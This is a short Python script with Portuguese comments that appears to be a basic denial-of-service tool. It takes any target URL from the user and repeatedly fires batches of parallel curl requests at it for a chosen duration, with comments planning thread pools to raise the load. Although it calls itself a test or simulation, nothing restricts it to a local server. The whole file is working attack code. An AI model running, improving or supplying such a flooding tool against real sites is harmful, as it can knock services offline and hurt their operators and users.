import subprocess
import time
import os

#lá em baixo fazer um wrapper
#simpleDosAttack
#apenas para teste(while true)
#criar pull de threads onde essas x threads irão executam um X pull
#passar tudo para uma função
def setupEnviroment():
    try:
        with open("index.html", "w") as f:
            f.write("<h1>Target Server</h1>")
        print(f"[+] Ambiente Preparado (index criado).")
    except Exception as e:
        print(f"[-] Erro ao preparar ambiente: {e}")

def executeCurlRequest(url):
    return subprocess.Popen(["curl", "-Is", "-o", "/dev/null", url],
                          stdout=subprocess.DEVNULL,
                          stderr=subprocess.DEVNULL)

def runAttackBatch(attackFunction, url, count, delay):
    currentBatch = []
    for i in range(count):
        process = attackFunction(url)
        currentBatch.append(process)
    
    print(f"[*] Batch de {count} requisições disparado. Aguardando {delay}s...")
    time.sleep(delay)
    return currentBatch

def simpleDosAttack():
    urlTarget = input("Digite a URL alvo: ")
    try:
        reqCount = int(input("Quantidade de requisições por ciclo (X): "))
        waitTime = int(input("Intervalo entre ciclos (segundos): "))
        totalDuration = int(input("Duração total do ataque (segundos): "))
    except ValueError:
        print("[-] Erro: Quantidade e Tempo devem ser números inteiros.")
        return

    setupEnviroment()
    allProcesses = []
    startTime = time.time()
    endTime = startTime + totalDuration

    print(f"\n[!] Iniciando Simulação em: {urlTarget}")
    print(f"[!] Após {totalDuration}s o ataque irá cessar")

    try:
        while time.time() < endTime:
            batch = runAttackBatch(executeCurlRequest, urlTarget, reqCount, waitTime)
            allProcesses.extend(batch)
            allProcesses = [p for p in allProcesses if p.poll() is None]
            remaining = int(endTime - time.time())
            if remaining > 0:
                print(f"[i] Tempo restante: {remaining}s")

        print("\n[+] Tempo limite atingido.")

    except KeyboardInterrupt:
        print("\n\n[!] Interrompido pelo usuário.")
    
    finally:
        print("[*] Efetuando cleanup de processos...")
        for p in allProcesses:
            p.terminate()
        
        if os.path.exists("index.html"):
            os.remove("index.html")
            
        print("[+] Todos os processos encerrados e arquivos removidos.")
        
if __name__ == "__main__":
    simpleDosAttack()